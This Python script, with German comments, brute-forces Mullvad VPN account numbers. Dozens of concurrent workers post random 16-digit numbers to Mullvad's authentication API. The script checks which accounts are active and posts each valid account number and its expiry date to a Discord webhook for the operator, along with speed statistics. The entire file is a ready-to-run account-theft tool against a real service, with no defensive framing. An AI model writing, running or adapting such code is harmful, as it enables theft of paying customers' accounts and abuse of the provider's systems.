import aiohttp
import asyncio
import random
import time
import sys
import uuid
import os

# =================================================================
# KONFIGURATION ÜBER UMGEBUNGSVARIABLEN
# =================================================================
# Die Webhook-URL MUSS als Umgebungsvariable 'DISCORD_WEBHOOK' gesetzt sein.
WEBHOOK_URL = os.environ.get("DISCORD_WEBHOOK")

# Anzahl der parallelen Tasks (Standard: 60)
CONCURRENT_TASKS = int(os.environ.get("CONCURRENT_TASKS", 60))
# =================================================================

MULLVAD_API_URL = "https://api.mullvad.net"
INSTANCE_ID = str(uuid.uuid4())[:8]

stats = {"checked": 0, "start_time": time.time(), "last_discord_update": 0}

async def check_mullvad_account(session, account_number, semaphore):
    async with semaphore:
        token_url = f"{MULLVAD_API_URL}/auth/v1/token"
        try:
            async with session.post(token_url, json={"account_number": account_number}, timeout=5) as r:
                stats["checked"] += 1
                if r.status == 200:
                    data = await r.json()
                    token = data.get("access_token")
                    headers = {"Authorization": f"Bearer {token}"}
                    async with session.get(f"{MULLVAD_API_URL}/accounts/v1/accounts/me", headers=headers, timeout=5) as info_r:
                        if info_r.status == 200:
                            info_data = await info_r.json()
                            expiry = info_data.get("expiry")
                            if expiry:
                                return True, account_number, expiry
        except Exception:
            pass
        return False, account_number, None

async def send_to_discord(session, message):
    if not WEBHOOK_URL:
        return
    try:
        full_message = f"[{INSTANCE_ID}] {message}"
        async with session.post(WEBHOOK_URL, json={"content": full_message}) as r:
            pass
    except Exception:
        pass

async def status_logger(session):
    idx = 0
    while True:
        await asyncio.sleep(0.5)
        elapsed = time.time() - stats["start_time"]
        cps = stats["checked"] / elapsed if elapsed > 0 else 0
        
        if idx % 20 == 0:
            print(f"[{INSTANCE_ID}] Geprüft: {stats['checked']} | Speed: {cps:.2f} Keys/Sek")
        
        current_time = time.time()
        if current_time - stats["last_discord_update"] >= 10:
            status_msg = f"📊 Status-Update: `{stats['checked']}` Keys geprüft | Speed: `{cps:.2f}` Keys/Sek"
            await send_to_discord(session, status_msg)
            stats["last_discord_update"] = current_time
            
        idx += 1

async def worker(session, semaphore):
    while True:
        key = ''.join(str(random.randint(0, 9)) for _ in range(16))
        is_valid, checked_key, expiry = await check_mullvad_account(session, key, semaphore)
        if is_valid:
            message = f"⭐ **Gültiger Schlüssel gefunden!** `{checked_key}` | Ablauf: `{expiry}`"
            print(f"\n{message}\n")
            await send_to_discord(session, message)

async def main():
    if not WEBHOOK_URL:
        print("⚠️ WARNUNG: Keine 'DISCORD_WEBHOOK' Umgebungsvariable gefunden!")
        print("Das Skript wird scannen, aber KEINE Ergebnisse an Discord senden.")
    
    semaphore = asyncio.Semaphore(CONCURRENT_TASKS)
    connector = aiohttp.TCPConnector(limit=CONCURRENT_TASKS)
    
    async with aiohttp.ClientSession(connector=connector) as session:
        await send_to_discord(session, "🚀 Instanz auf Server gestartet...")
        asyncio.create_task(status_logger(session))
        tasks = [asyncio.create_task(worker(session, semaphore)) for _ in range(CONCURRENT_TASKS)]
        await asyncio.gather(*tasks)

if __name__ == "__main__":
    try:
        print(f"🚀 Starte sicheren Railway-Scanner [ID: {INSTANCE_ID}]...")
        asyncio.run(main())
    except KeyboardInterrupt:
        print(f"\n🛑 Scanner [ID: {INSTANCE_ID}] gestoppt.")
